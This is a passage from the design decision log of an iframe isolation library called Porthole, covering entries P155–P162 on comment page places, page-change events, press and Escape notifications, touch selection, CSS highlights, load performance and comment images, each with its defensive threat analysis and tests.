  layout, and the frame's first words still need a window to go to.
- *Any window at a plan origin*: the source check is what tells the host's window from another
  page of the same origin that holds the frame; the opener is the one window that drew it.

**Revisit when** a host draws into a window it didn't open (a window opened by another of its
windows, a frame of a popup), or the platform gives a message the window of the target's realm.

## P155 · 2026-11-20 · Where the reader is in the page: its page, the fragment that names an element, the scroll (`place`) · Accepted

Amends P053 (what `selected` carries, and the host's annotation calls). From Raft: every comment on
an Artifact page should record where in the page the reader was, so its `Where:` line can say
`report.html#pricing` and a reader can jump there; element and text comments (anchors from a pick)
and whole-page comments alike (written in Raft's own UI, with no pick). A later use: a desktop
"open in main window" that opens the page again at the same place.

**Context.** The host doesn't know where in its content a frame is. A set's other pages open in the
frame (P084), and the host is told only enough to take the next load as the same content (P098:
`pagesOfSet` keeps the notice to itself); an in-page section is the address's fragment, which only
the frame can read; and the document's scroll comes only with a mark's report (P132). An address's
query and fragment are where a viewer's data would be (P080: a blocked navigation's sentence names
the address without them): a single-page app keeps its route and state there, a sign-in its token.
So the fragment can't be told as it is: only where it plainly names a section of the page.

**Decision.**
1. **`PagePlace`**: `{ page?, hash?, scroll }`, read in the shell.
   - `page`: which of the content's own pages (P084) it is, named as the shell names one, `./` and
     its path (`"./report.html"`, `"./"` for an entry at the files' root): the document's address
     as it loaded, read once at the shell's start, before content runs, without its query or
     fragment, its files' address as `./` (so never the sealed access, P083). An address the page's
     scripts give it later (`history.pushState`, a single-page app's routes) isn't followed: the
     page is the one the server served. Absent for content without files of its own (a fragment, a
     document of its own, an opaque display), and for an address that isn't printable ASCII under
     `./` within 2,048 characters.
   - `hash`: the address's fragment as `location.hash` says it (`"#pricing"`, percent-encoded),
     **only where it names an element in the page**, by HTML's rule for the indicated part: an
     element whose id is the fragment, else an `<a>` whose `name` is (the HTML elements named so,
     at most 64 looked at), first as written, then percent-decoded (`PAGE_HASH`,
     `src/shell/annotate.ts`). `#top` with nothing so named is the top of the page, not an element:
     not told. Any other fragment (a route, `#access_token=…`, state) is never told. Printable
     ASCII, at most 256 characters with its `#` (a longer one isn't cut: a cut one names nothing).
     Read now, when asked: the fragment the page is at.
   - `scroll`: the document's scroll (P132's `scroll`, the same reading).
   Each read through the DOM's own functions and getters, taken before content runs
   (`getElementById`, `getElementsByName`, `localName`, `decodeURIComponent`, the `location`
   object's own `hash` getter); built as object literals, so nothing content puts on
   `Object.prototype` reaches it; reading the page throwing tells no `hash`.
2. **On every `selected`**, as `place`, at the report's own scroll: an element or text comment gets
   it with its anchor, nothing to ask.
3. **`annotations.place()`**, for a comment on the whole page: a request, `porthole/annotate.place`
   (`{}`, with an id), answered at once by the annotation runtime with the `PagePlace`; the host
   resolves with it, rebuilt, or with `"unsupported"` (no frame has finished its handshake, an older
   shell's "isn't offered here", a malformed answer, none within
   `ANNOTATION_LIMITS.placeTimeoutMs`, 3 s, or a new run or the display's end while it waits). It is
   asked of the page the frame shows now, another page of the set too. Rejects with a `TypeError`
   where the config doesn't declare `annotate`, as the other annotation calls throw. Kept for no
   later frame. React: `place()` on the `ref` (`PortholeFrameHandle`), `"unsupported"` with no
   display, an error to `onHostError` (kind `"annotations"`).
4. **The shell's own listener leaves a spliced runtime's own requests to it** (`ownRequests`, a
   lookup with no prototype that the annotation runtime fills): it answers `annotate.place` with no
   error beside the answer, and the shell names nothing of annotations' (a config without
   `annotate` has nothing of it).
5. **The host checks it** (`parsePlace`, exported): `scroll` as P132's; `page` a string of at most
   `ANNOTATION_LIMITS.page` (2,048) printable ASCII characters under `./` with no `?`, `#`, quote,
   angle bracket or backtick; `hash` at most `ANNOTATION_LIMITS.hash` (256), a `#` and printable
   ASCII with no quote, angle bracket or backtick (an address's own serialization: a space and
   non-ASCII percent-encoded). Rebuilt from those fields. A malformed `place` on `selected` drops the
   report (P053: dropped, never repaired); a malformed answer is `"unsupported"`.

**Compatibility.** Only added. An older shell sends no `place` and answers the request with an
error (`"unsupported"`); an older host drops the field (reports are rebuilt from known fields) and
never asks. The shell runtime every served document carries changes (`ownRequests`), and so does the
annotation runtime (their pinned hashes, P145); find's, `use` and `legacy` are unchanged.

**Threat.** No wall, gate, rate or method of an existing capability moves; nothing goes into the
frame but a request with no parameters, which tells the page only that the host asked (as a find
query tells it more). What it opens, and its bound:
- *A viewer's data in the address.* The query is never read; the fragment is told only where an
  element of the page has it for its id or name. A page could still name an element after data it
  put in its own address (an id `token-…`, then `location.hash` to it): that is the page saying it,
  as it can in a label or a heading (P152). The rule keeps an honest page's routes and tokens out of
  comments; a dishonest page can say anything in any report, and a `place` is its word.
- *The path.* The page's path is the file the content server answered with, under the version's own
  address, read before content runs: as P080 and P084 already name a page to the host (a blocked
  navigation, `porthole/navigating`), without query or fragment. A single-page app's route reached
  by a navigation is in that path (the server answers it with the entry, P081); one its scripts gave
  it is not.
- *The sealed access* (P083) is never in it: the files' address is `./`.
- *What the page learns*: that the host asked, when; nothing of the host's.
- *Cost*: an answer per ask, at most 64 named elements looked at and two lookups by id; asks are the
  host's own.
Every `place` is the page's word: where to open it, never a fact (THREAT_MODEL §7); a host that
opens a page at a stored place opens it at the content's own address with that path and fragment,
and the page decides what it shows there.

**Tested.** `test/annotate.test.ts` "where the reader is in the page (P155)": `parsePlace` (kept and
rebuilt; every ASCII character in a page and a hash, the shell's shapes and the host's alike; at and
past the limits; a page that isn't under `./`, has a query or fragment, or isn't an address's
serialization; malformed ones drop a `selected`); `PAGE_HASH` over a stand-in document (an id, an
`<a name>`, percent-decoded, told as written; a route, a token, state, a name that isn't an `<a>`'s,
`#top`, a case that differs, malformed escapes, not told; 256 characters and 64 named elements at
and past the bound; a DOM that throws or lies about its list tells none); the annotation runtime
itself, run over a stand-in window with the shell's own definitions (a set's page by its path with
the sealed access as `./` and no query; a token's or a route's fragment not told; no page without
files; the page as it loaded, the fragment as it is now; only the host's request, from its window
and origins, with an id, answered); the wiring (built-ins taken before content runs, every
`selected` through it, the request answered with nothing else, the shell's listener leaving it and
naming nothing of annotations'); `createHost` (asked once the handshake is done, answers rebuilt, an
answer to another id or a second one ignored, an older shell's error, a malformed answer and none in
time `"unsupported"`, a new run and the display's end too, not kept for a later frame, a `TypeError`
without `annotate`, a `selected`'s `place` kept and a malformed one dropping it).
`test/framed-by.test.ts`: the shell's and annotations' new pins. `test/react-ssr.test.ts`: the
handle's `place`. Run through a Vitest-free shim where they were written (test runs being paused
there): `annotate.test.ts`, `framed-by.test.ts`, `shell.test.ts`, `find.test.ts`, `links.test.ts`,
`react-ssr.test.ts`, `agreement.test.ts`, `weakenings.test.ts`, `controls.test.ts` pass; the new
tests fail with `PAGE_HASH` telling every fragment. Written and not run there (CI runs them):
`leak/annotate.spec.ts` "where the reader is in the page…" (three engines: a token, a route, state
and `#top` in the frame's address not told; `#pricing`, a percent-encoded id and an `<a name>` told
with the scroll it went to; a pick's `place`; nothing the host heard names the data) and
`leak/served/files.spec.ts` "where the reader is: another page of the set…" (the entry as `./`;
another page by its path, its query and fragment data left out; a fragment that names its section;
a `pushState` route not followed; nothing names the sealed access). No negative control: nothing
here is a defense of the isolation; the fragment rule is held by the probes above.

**Rejected.**
- *The fragment as it is, or with a deny-list of data-looking ones* (`=`, `/`, long ones): a
  route or token can look like anything; naming an element is the one test that says it is a
  section.
- *An event at each `hashchange` and scroll (throttled)*: a stream the host must follow for a value
  it needs only when a comment is written; P132 chose the same against a scroll stream.
- *The page's path as it is when asked*: a single-page app's route, given by its scripts, is its
  state, as its fragment is.
- *`place` on the anchor (stored with it, P152's way)*: the anchor says how to find its target
  again; where the reader was is the report's, as `scroll` and `pointDocument` are, and a whole-page
  comment has no anchor. The host stores it beside the anchor.
- *A capability of its own*: it is for comments, and a host that comments declares `annotate`.

**Known limits.** A page that scrolls a box of its own rather than its document has `scroll` 0 (as
P132's). A page that names no section by id has no `hash` to tell; the anchor's `context` (P152)
still says where a pick was. On WebKit, a display without files (an inline or srcdoc page) never
tells a `hash`: following a link within the page fires the host's `<iframe>` a `load` about 0.1 s
later (P142), which such a display takes as the content navigating away (P031), so it starts again
at the top, with no fragment. A set's pages (files) keep their display there (P142's `same` notice),
so they tell it.

**Revisit when** a host wants the place without `annotate` (a link to a section, a viewer's own
bookmark), a page's own scrolling box, or the place told as it changes.

## P156 · 2026-11-20 · The host hears which page of the set the frame is on (`page`) · Accepted

Amends P084 and P098 (what the host is told of a set's pages). From Raft: an Artifact made of many
files opens at its entry, and a link in it opens another of its pages in the same frame (P084). The
host kept treating the frame as the page it framed: a comment written on the page the link opened
was filed under the entry (only P155's `place.page` said where it was), the entry's marks were shown
on the other page, and that page's own comments were never marked. A host can learn the page from a
`selected` or `annotations.place()` (P155), but only when the reader comments, so after a link back
it went on believing the last page it heard of.

**Context.** Every page of a set already tells the host where it goes and where it is
(`porthole/navigating`: the leaving page's address, `arrived` from the page that opened, P084,
P098), and `pagesOfSet` decides from them which loads are the set's own; it kept the page to itself.
The shell adapter's `navigating` event comes as a page leaves, before its load and for a load that
may never come (a navigation cancelled), so it can't say where the frame is.

**Decision.**
1. **`DisplayEvents.page`**, `{ page }`: the frame is on another page of its content's own files.
   `page` is named as a `PagePlace`'s (P155): `./` and its path, without query or fragment, printable
   ASCII under `./` within `ANNOTATION_LIMITS.page`, from the notice's address (the shell's
   `ownAddresses`: the files' address as `./`) by `pageOfAddress`, the same check `parsePlace` makes
   of a place's `page`. So the two name one page by one string. An address that isn't one names
   none, and nothing is told (the load is still taken as the set's, as before).
2. **When.** `pagesOfSet` tells it for each load it takes on a page's notice for the mounted version
   (the leaving page's word before the load, or after it while the load waits), and for each
   arriving page's own notice for that version whenever it comes, before its load or after (the
   document that sends it is the one in the frame). The host tells a page once: not again while the
   frame is on it (the leaving page's word and the arriving page's are one move).
3. **Not for a navigation within the page** (`same`, P142: a fragment, history between a document's
   entries): the page is the one it was, and P155 rejected a stream of fragments; a host asks
   `annotations.place()` for the fragment when it needs it. Not for a single-page app's own routes
   (`pushState`, never announced). Not for content leaving the set: that stays `navigated` (P031).
4. **A run starts on the page the host framed.** Its first page says nothing (a ticket's answer,
   P098), and the host knows which it framed: `initialized` starts every run (a restart included),
   and `page` comes only after it; a move before the run's handshake is told right after
   `initialized`. A new run forgets the page.
6. **At most `PAGES_PER_SECOND` (4) a second** (after the review): a page's notices are its own
   word and reach the host before any of the bridge's gates, so a page could say it moved between
   `./a` and `./b` with no load, and each word would be an event. Counted in a sliding second, as
   `tracked`'s are (P112); past it nothing is dropped for good: the page the frame is on is kept
   and told once, by one timer, when the second frees, so the host always ends on the page last
   said. A new run, and the display's end, clear that timer; the second's count goes on across
   runs (a restart is no way past it). Four is above any person's pace through links.
5. Only a display whose content comes with files of its own (served, an artifact with a version)
   and only from a shell that names the version (P098). React: `onPage`.

**Compatibility.** Only added; no shell, runtime or wire change (no pinned hash moves). An older
host never hears it. A newer host with a content server from before P098 hears no `page` (its
notices name no version).

**Threat.** Not a weakening: nothing new reaches the frame, no wall, gate or rate moves, and the
host already heard every one of these addresses (`porthole/navigating`, P084; and `place.page`,
P155). What the host now gets is the same address, without query or fragment, at the moment its own
check took the load as the set's. The sealed access is never in it (the shell names its files'
address as `./`, P083). It is the page's word, as every report is (THREAT_MODEL §7): a page can name
another page of its set than the one it is (as it can in a `place`), and a host uses it to choose
which page's things to show, never as a fact or a permission.

**Tested.** `test/pages-of-set.test.ts` "which page of the set the frame is on (P156)": a load taken
on the leaving page's word, the arriving page's word before and after its load, a waiting load and
its late word, back to `./`; not a document that stayed (its load taken or waiting), a word no load
took, another version's page, one that won't say which, nor a display without files.
`test/files.test.ts` (`createHost`): a move before the handshake told right after `initialized`,
each page once, no query or fragment, an address that is no place's page told as none, a run started
again on the framed page; a burst of notices told at most `PAGES_PER_SECOND` in a second, the last
page told as the second frees and nothing after, a run started again while a page waits never told
it. Written and not run here (CI runs them): `leak/served/files.spec.ts`, the
link cases (`./about`, then `./`; with the leaving page's notice dropped or late; without the
Navigation API) and the link down a page (only `./about`, never its fragments). No negative control:
nothing here is a defense of the isolation.

**Rejected.**
- *The shell adapter's `navigating` as the event*: it comes as a page leaves, before a load that
  may never happen, and never from a page that opened without the Navigation API (Safari before 26).
- *The page with its fragment, at every `hashchange`*: P155's rejected stream; the fragment is
  `place()`'s, when the host needs it.
- *The first page told too, from its shell's hello*: a change to the shell and every pinned hash for
  what the host already knows (it framed that page); `initialized` says a run began there.
- *Dropping words past the rate*: the host would be left on a page the frame has left.
- *Telling every notice and letting the host dedupe*: the leaving page's and the arriving page's
  word for one move would be two events, and a word no load took would be a page the frame never
  showed.

**Revisit when** a host frames a set without knowing which page it framed (a clean address that
redirects), wants the fragment as it changes, or a single-page app's routes.

## P157 · 2026-11-23 · Frame presses and unhandled Escapes (`press`, `escape`) · Accepted

From Raft (`#proj-workspace:#385`): a host showing menus, popovers, or comment cards beside a frame
needs to know when the person clicks inside the frame or presses `Escape` there without relying on
window-`blur` guesses (which miss clicks when focus is already inside the frame and don't exist for
arbitrary popovers) or annotation-only `cancelled` reports (which are only sent in annotation mode).

**Decision.**
1. **Protocol notifications.** Add `PRESS_METHOD` (`"porthole/press"`) and `ESCAPE_METHOD`
   (`"porthole/escape"`) in `protocol/mcp-apps.ts` (and re-exported from `@botiverse/porthole`),
   sent by `SHELL_RUNTIME` through `post(...)` only when `window.parent !== window && !hostless`.
   - *Press*: window capture-phase `pointerdown` (`{ capture: true, passive: true }`), installed
     before `__ANNOTATE__` and before content runs, firing only when `event.isTrusted === true`.
     Running on capture-phase `pointerdown` orders `press` strictly before `__ANNOTATE__`'s marker
     `click` → `activated` report without coupling annotation mark ids into `runtime.ts`, so a host
     can dismiss an open card on `press` while preserving same-marker toggle state across `click`.
   - *Escape*: window bubble-phase `keydown`, skipping `isTrusted !== true`, non-`Escape`, `repeat`,
     `isComposing`, `keyCode === 229`, and synchronous `defaultPrevented`. Because browsers flush a
     microtask checkpoint after each individual event listener on `window`, a microtask queued inside
     the shell's listener would run before content's own bubble listener on `window`; instead, a
     next-task check via captured `window.setTimeout(..., 0)` re-reads native `defaultPrevented`
     after event dispatch finishes across all listeners, emitting `porthole/escape` only if still
     uncancelled. All prototype getters (`key`, `keyCode`, `isComposing`, `repeat`,
     `defaultPrevented`) and `window.setTimeout` (`deferInteraction`) are captured via `getterOf` /
     `callOf` before any content executes.
2. **Host events and rate cap.** Add `DisplayEvents.press` (`undefined`) and `DisplayEvents.escape`
   (`undefined`) and React props `onPress` / `onEscape` on `PortholeFrame`.
   - Any notification arriving before `initialized`, or any message carrying an `id` (request), is
     dropped.
   - Each kind (`press`, `escape`) is independently capped at `INTERACTIONS_PER_SECOND` (`20`) per
     sliding second at mount scope (surviving `reload()` and `navigated` restarts).
3. **Host security duty (THREAT_MODEL §6).** Both are untrusted UI hints (content can forge or
   suppress them within the rate cap). Hosts may use them to dismiss empty menus or popovers, never
   to discard unsaved input, close confirmation dialogs, or grant user activation / gates.

**Compatibility.** Additive on the host API; changes `SHELL_RUNTIME` bytes (pinned hash updated in
`test/framed-by.test.ts`; `annotate`, `find`, `use`, and `legacy` unchanged). Hosts should upgrade
their content server alongside `@botiverse/porthole` so frames run the updated shell runtime.

**Tested.** `test/interactions.test.ts` (`SHELL_RUNTIME` listener ordering before `__ANNOTATE__`,
trusted/untrusted/prevented/composing/repeat/keyCode 229/shadowed getter & `window.setTimeout`
checks in `node:vm`, hostless & top-level silence; `createHost` pre-`initialized` drop, request `id`
drop, independent per-kind `INTERACTIONS_PER_SECOND` cap & restart persistence),
`test/framed-by.test.ts` (updated shell runtime hash), and `leak/served/files.spec.ts` (real click,
unhandled Escape, and page-prevented Escape in Playwright). No negative control: neither is an
isolation wall.

## P158 · 2026-11-25 · Host-controlled touch text-selection guard (`touchSelection`) · Accepted

From Raft (`#proj-mobile:#366`): on touch screens, framed interactive HTML pages compete with
browser text-selection handles and the iOS long-press callout (`-webkit-touch-callout`), whereas
standalone tabs, external embeds, and public share pages without a host comment bar still rely on
native text selection and copy. CSS placed on the outer `<iframe>` wrapper cannot cross into the
framed document, and rewriting HTML bytes on the content server would suppress selection on
standalone/public views that have no comment bar.

**Decision.**
1. **Protocol field (`hostContext`).** Add `PORTHOLE_TOUCH_SELECTION` (`"porthole/touch-selection"`)
   in `protocol/mcp-apps.ts` (and re-exported from `@botiverse/porthole`), carried in `HostContext`
   as `"none"` when the host disables touch text selection and omitted otherwise. Older shells ignore
   unknown `hostContext` fields; older hosts omit it; standalone tabs and hostless embeds never
   receive a `hostContext`.
2. **Host API and React binding.** Add `TouchSelection` (`"auto" | "none"`),
   `MountOptions.touchSelection`, `DisplayControls.setTouchSelection(mode)`, and React prop
   `PortholeFrameProps.touchSelection`. Changing the prop updates `hostContext` in place via
   `ui/notifications/host-context-changed` without reloading the frame, and every new page of a
   served file set receives the current setting on `ui/initialize`.
3. **Shell runtime.** In `SHELL_RUNTIME`, `touchSelectionFollows()` runs on both `applyTheme`
   (`ui/initialize` and `ui/notifications/host-context-changed`) and `renderDocument` (after
   `document.head.replaceChildren` so whole-document replacement preserves it). When
   `lastContext["porthole/touch-selection"] === "none"`, the shell appends a `<style
   data-porthole-touch-selection>` (carrying the frame's CSP `nonce` when present) using a
   zero-specificity `@media (pointer: coarse)` rule that sets `-webkit-user-select: none;
   user-select: none; -webkit-touch-callout: none` on `:where(:root, :root *)` while restoring
   `text` / `default` on `input`, `textarea`, and `[contenteditable]`. Toggling back to `"auto"`
   removes the `<style>` node without firing `themeEvent`.

**Compatibility.** Additive on the host API; changes `SHELL_RUNTIME` bytes (pinned hash updated in
`test/framed-by.test.ts`; `annotate`, `find`, `use`, and `legacy` unchanged). Hosts should upgrade
their content server before or alongside `@botiverse/porthole` so frames run the updated shell
runtime.

**Tested.** `test/touch-selection.test.ts` (VM tests for `SHELL_RUNTIME` initial `"none"`, live
toggle off/on via `host-context-changed`, preservation across `renderDocument`, CSP nonce,
default/omitted silence; `createHost` `MountOptions.touchSelection` & `setTouchSelection()`) and
`test/framed-by.test.ts` (updated shell runtime hash). No negative control: touch selection is a
host-driven UX policy, not an isolation wall.

## P159 · 2026-11-27 · Native text highlights (`CSS.highlights`) and document-coordinate annotation layer · Accepted

Amends P104 and P147. From Raft (`#proj-workspace:ec7424ff`, 60fps Android screen recording):
scrolling a Markdown Artifact with comments, both the yellow text highlight and the inline `💬1`
marker froze on alternate frames and lagged 1–2 frames (~12 px) behind the text, causing the
underline to cut across letters like a strikethrough until scrolling stopped.

**Context.** P147 placed all marks and markers inside a `position: fixed` viewport layer and used
a CSS scroll-driven animation (`animation-timeline: scroll(root y)` with `calc(-1px * var(--ride))`)
while continuing to run `draw()` on every `scroll` event. In practice, that mechanism fell back to
the main thread on Android WebViews, is unsupported on Firefox and Safari/iOS < 26, and suffered
from per-frame DOM destruction/recreation (`replaceChildren` + `display: none` + `elementsFromPoint`)
on every scroll event.

**Decision.**
1. **Text highlights via browser-native CSS Custom Highlight API (`CSS.highlights` + `::highlight(...)`).**
   When `CSS.highlights` and `Highlight` exist (Baseline across Chrome/Android WebView 105+,
   Safari/iOS WKWebView 17.2+, Firefox 140+), `ANNOTATE_RUNTIME` captures `CSS.highlights`,
   `Highlight`, and `HighlightRegistry.prototype.set|delete` before content runs and paints posted
   text marks, drafts, active/flashing marks, and followed text selections through six prioritized
   `porthole-*` highlight ranges (`porthole-draft`, `porthole-mark`, `porthole-draft-active`,
   `porthole-mark-active`, `porthole-mark-flash`, `porthole-held`), styled via an injected
   `<style data-porthole-highlights>` (carrying the frame's CSP `nonce` when present, using
   longhand `text-decoration-*` properties for WebKit compatibility). Before registering ranges in
   `CSS.highlights`, `textRangeOf(range)` normalizes any Element-node endpoints (such as triple-click
   selections) onto the first/last intersecting Text nodes so WebKit paints them reliably. Focus
   flashes step down in two stages (`0.45 → 0.30 → normal`, 900 ms + 900 ms). No content DOM nodes
   are mutated, and browsers without `CSS.highlights` cleanly fall back to `.mark.text` overlay
   boxes.
2. **Document-coordinate `position: absolute` annotation layer.** Replace `position: fixed` +
   `.ride` (`animation-timeline: scroll(root y)`) with `position: absolute; top: 0; left: 0;
   overflow: clip` sized on each draw to the document's own `scrollWidth × scrollHeight` (measured
   while the layer is temporarily clipped to `0 × 0`, preserving marker focus and guaranteeing zero
   scroll inflation when content grows or shrinks). Every marker, element mark, and outline is
   positioned relative to the layer's measured viewport origin (`rect.left - originX`,
   `rect.top - originY`), so every engine's native document compositor moves them in lockstep with
   the page in both axes — including Android WebView, iOS WKWebView, Safari, and Firefox.
3. **Zero per-frame redraws on root scroll.** Skip `redraw()` during root `scroll` events unless
   element picking (`hover !== null`) or an inner scroll container (`!isRootScroll(event.target)`)
   scrolled; refine newly visible offscreen markers once scrolling settles (150 ms). Preserve
   natural line-centered placement for offscreen markers above the viewport (`line.bottom > 0`
   guard on top-edge clamping) so scrolling back up never shifts them.

**Threat.** Amends P053 and P104's rejection of the CSS Custom Highlight API for text annotations
(while keeping it rejected for `find`, P131).
- **No new confidentiality leak:** every mark's anchor, kind, and count already arrive in the
  frame's window via `show`, where content can listen (P104), and a followed selection is already
  readable by content via `getSelection()`. `CSS.highlights` holds only the same ranges.
- **Content-readable/writable highlight registry (accepted for text annotations):** unlike the
  closed shadow root, `CSS.highlights` is shared with content, so content scripts can now read the
  registered `Range` objects, clear or restyle `porthole-*` highlights, or register fake highlights
  under the same names. This is accepted because content could already cover or hide the annotation
  layer (P104) and draw look-alike yellow underlines/fills anywhere in its own document; clickable
  markers and `activated` event routing remain in the closed shadow root, and `FIND_RUNTIME`
  stays off `CSS.highlights` so in-page search queries remain hidden from content (P131).
- **CSP nonce on `<style data-porthole-highlights>`:** content can read the `nonce` attribute on
  the injected `<style>` node; this is the same risk already recorded and accepted in P054 (the
  frame already carries the nonce on the shell's own `<script>`/`<style>`).

**Compatibility.** No host API or wire change; changes `ANNOTATE_RUNTIME` bytes (pinned hash
updated in `test/framed-by.test.ts`; `shell`, `find`, `use`, and `legacy` unchanged). Hosts should
upgrade their content server alongside `@botiverse/porthole` so frames run the updated annotation
runtime.

**Tested.** `test/annotate.test.ts`, `test/find.test.ts`, `test/framed-by.test.ts`, and
`leak/annotate.spec.ts` (all 62 Chromium tests plus Firefox scroll-without-draw verification and
strict-CSP nonce check).

## P160 · 2026-11-27 · Default non-selectable interactive controls (`user-select: none`) · Accepted

From Raft (`#proj-workspace:#460`, `raft-design#1483`): when native touch text selection is
enabled on HTML Artifacts, long-pressing an interactive control (a button or slider) in an
agent-authored HTML page that did not set `user-select: none` pops up browser selection handles
instead of cleanly operating the control. Already-published HTML pages cannot be retroactively
edited by their authors.

**Decision.**
1. **Zero-specificity default rule.** Inject
   `:where(button, input[type="range" i], [role="slider"], [role="button"]) { -webkit-user-select: none; user-select: none; }`
   into every Porthole-rendered page.
2. **Both fragment and whole-document paths.** Include the rule in `BASE_STYLE`
   (`src/shell/document.ts`) for fragment displays, and prepend `<style
   data-porthole-control-select>` (carrying the frame's CSP `nonce` when present) as the first
   child of `document.head` inside `renderDocument` (`src/shell/runtime.ts`) via pre-content native
   DOM getters/methods so whole HTML documents keep the default after
   `document.head.replaceChildren(...)`. Placing the zero-specificity rule first in `<head>` ensures
   any author stylesheet rule — including `* { user-select: text }` or `:where(button) {
   user-select: text }` — overrides it by specificity and/or cascade order.

**Compatibility.** No host API or wire change; changes `SHELL_RUNTIME` bytes (pinned hash updated
in `test/framed-by.test.ts`; `annotate`, `find`, `use`, and `legacy` unchanged). Hosts should
upgrade their content server alongside `@botiverse/porthole` so served documents receive the
updated shell runtime.

**Tested.** `test/shell.test.ts` (`BASE_STYLE`), `test/touch-selection.test.ts` (VM tests for
`controlSelectDefaults` prepend order before author `<style>`, CSP `nonce`, and tampered
prototypes), `test/framed-by.test.ts` (updated shell runtime hash), and real-browser Playwright
verification of computed `user-select` on controls, normal text, and author overrides. No negative
control: interactive-control selection defaults are a UX policy, not an isolation wall.

## P161 · 2026-12-03 · Served load performance: parallel script preload, daily SIV sealed paths (P083), and hidden parallel-mount (P125) · Accepted

From Raft (`#proj-workspace:#494` / `#proj-workspace:#495`): slow-network profiling (150 ms RTT,
10 Mbps) of a multi-file Artifact showed three Porthole-layer costs: (a) `runScripts` awaited each
external `<script>` serially before inserting the next (~2.0 s vs ~0.4 s as a normal webpage),
(b) random-IV sealed paths (`P083`) busted 100% of browser HTTP cache across re-opens (0/30 hits),
and (c) sequential door-then-content mounting (`P125`) added a full serial RTT before the content
document even started loading.

**Decision.** Three targeted changes that preserve every isolation boundary (the browser's own
parser remains the sole HTML trust boundary; server-side HTML rewriting is deferred until post-fix
measurements justify `parse5`):

1. **Parallel external script preloading (`src/shell/runtime.ts`).** Before `runScripts`'s sequential
   insertion loop, emit `<link rel="preload" as="script">` (and `<link rel="modulepreload">` for
   `type="module"`, skipping `nomodule` and non-JS data scripts, matching `crossorigin`,
   `referrerpolicy`, `integrity`, `fetchpriority`, and `nonce`) for every external script in the
   already-stripped `scripts` list, then remove those `<link>` nodes in `finally`. Execution order is
   unchanged, CSP `script-src` continues to govern every preload, and browsers fetch all external
   scripts concurrently.
2. **Deterministic 24-hour SIV sealing (amends P083; `src/server/keys.ts`, `src/server/server.ts`,
   `src/shell/runtime.ts`).** `createKeys.seal` derives an independent `files-iv` subkey via
   `HMAC-SHA256(secret, "porthole/files-iv")` and computes a synthetic 96-bit IV as
   `HMAC-SHA256(sealIvKey, "porthole/files-siv\0" + canonicalJson(value)).subarray(0, 12)` over the
   canonical plaintext (keeping `viewer` and `subject` inside the plaintext so different viewers
   never share an address).
   - Grants with `sessionSeconds < 86_400` keep exact original P083 semantics unchanged: standalone
     lifetime is capped at `min(access.expiresAt, now + 1h)`, renewed hourly.
   - Grants with `sessionSeconds >= 86_400` (`b: 1`) are quantized onto a 24-hour UTC bucket +
     1-hour midnight grace (standalone lifetime becomes 1–25 hours depending on UTC time of day;
     a `sessionSeconds = 86_400` grant opened at 23:30 UTC ends at 01:00 UTC next day, so hosts
     that want at least 24 hours across UTC midnight — such as Raft, granting `172_800` / 48 h —
     grant two or more days). Same-bucket calls to `__porthole/renew` return the identical address
     without rotating `history.replaceState` or busting cache; once `renew` returns
     `expires <= lastExpires`, the shell stops polling. Once `e` expires, subresource requests
     return 401 and the user/host recovers by re-opening or reloading from the host app, which
     mints a fresh ticket. Entry HTML remains `no-store` / `private, no-cache`, and every file
     request still runs the host's live `authorize` check (P050).
3. **Hidden parallel-mount (amends P125; `src/platform/types.ts`, `src/platform/web.ts`,
   `src/host/create-host.ts`).** Platforms that implement `SurfaceSpec.hidden` and
   `Surface.setVisible` advertise `supportsHiddenSurface: true` (`webPlatform` sets it, and appends
   the hidden 0×0 door iframe to `document.body` so adopter frame containers never hold two iframes
   simultaneously). On those platforms, `createHost` mounts the content iframe hidden and
   non-interactive (`visibility: hidden`, `opacity: 0`, `pointer-events: none`, `inert`,
   `aria-hidden="true"`, `tabindex="-1"`, retaining full layout dimensions so loading proceeds at
   full priority) in parallel with the door frame, and wraps the content surface in a single
   chokepoint that queues every incoming message (up to `HELD_MOST`, dropping any overflow rather
   than replaying it) and load event until the door answers `open`.
   Nothing reaches the bridge (`consent`, `confirm`, `show`, `handlers`, `resize`, `error`,
   `refused`, `muted`), `pagesOfSet`, `annotations`, `find`, `storage`, or host events while the
   door is pending; any content outcome (including failure/timeout) is preserved until the door
   opens. When the door answers `open`, the door is destroyed, the content frame is revealed, and
   queued messages/loads and any preserved outcome flush in order. If the door answers `blocked`,
   `framing`, or `timeout` — even after content ran — the queue is discarded and both frames are
   torn down immediately so the user never sees a painted pixel or any host UI. Accepted residual:
   scripts inside the hidden content frame run while the door is in flight, so actions that do not
   cross the host boundary (CSP-allowed network requests, or audio if autoplay is permitted) can
   occur before a blocked door tears the frame down. Platforms without `supportsHiddenSurface` keep
   the sequential door-first fallback.

**Compatibility.** Backward-compatible with existing sealed tokens (`unseal` still reads the 12-byte
IV prefix + AES-GCM ciphertext) and custom `PlatformHost` implementations. Updates `SHELL_RUNTIME`
bytes (`test/framed-by.test.ts` hash updated).

**Tested.** `test/files.test.ts` (24h deterministic SIV, viewer/subject isolation, same-day renew
no-churn, post-bucket rollover, revocation, and `< 24 h` short-session cap), `test/outcome.test.ts`
(parallel-mount hidden load, blocked-door teardown after handshake, handler/confirm gating, framing
silence), `test/framed-by.test.ts` (pinned shell hash), `leak/served/files.spec.ts` (real-browser
parallel script fetch verification + order preservation + same-day deterministic URL reuse), and
`leak/served/outcome.spec.ts` (real-browser MutationObserver proof that a blocked parallel-mount
content iframe is torn down without ever becoming visible). Full three-engine CI (`ci.yml`) and
negative controls run on the branch before merge.

## P162 · 2026-12-17 · Comment draft images (`comments.open(anchor, { draft, images })`) · Accepted

Amends P090 and P108. Interactive review pages (Raft's TasteLab-style review board,
`#proj-workspace:#526`) let a reviewer paste or pick screenshots directly beside each option inside
the page and then submit that item's comment. Previously `comments.open` carried text `draft` alone,
forcing the reviewer to re-paste images inside the host's composer separately.

**Decision.**
1. **`comments.open(anchor, { draft, images })`.** `images` is an optional array of at most **4**
   items (`MAX_COMMENT_IMAGES = 4`), each at most **10 MiB** (`MAX_COMMENT_IMAGE_BYTES = 10 MiB`),
   accepting `Blob` (including `File`), `ArrayBuffer`, or `ArrayBufferView` in the page. An empty
   array (`[]`) is valid and omitted from `CommentRequest`; non-arrays, sparse arrays, non-binary
   items, empty (`0`-byte) items, and invalid file names are refused as `invalid`; more than 4 items
   or any item past 10 MiB is refused as `too_large` before any handler runs.
2. **Host-side magic-byte verification (never trust the page's MIME type).** The shell encodes each
   image's bytes as base64 (preserving `File.name` when non-blank) after the click check (`P108`).
   On the host, `parseCommentRequest` checks encoded length bounds before decoding, decodes the
